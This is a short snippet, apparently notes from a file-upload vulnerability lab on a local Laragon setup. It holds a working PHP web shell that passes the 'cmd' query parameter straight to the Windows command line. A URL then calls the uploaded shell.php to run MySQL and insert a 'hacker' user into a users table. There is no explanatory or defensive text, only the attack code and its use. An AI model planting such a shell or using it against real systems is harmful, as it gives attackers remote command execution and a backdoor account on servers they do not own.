<?php if(isset($_GET['cmd'])) { echo "<pre>"; system("cmd /c " . $_GET['cmd']); echo "</pre>"; } ?>

http://localhost/demo-app/uploads/shell.php?cmd=C:\laragon\bin\mysql\mysql-8.3.0-winx64\bin\mysql.exe mysql -u root -e "INSERT INTO upload_vul.users (username, password) VALUES ('hacker', 'hack123');"



C:\laragon\www\demo-app\uploads
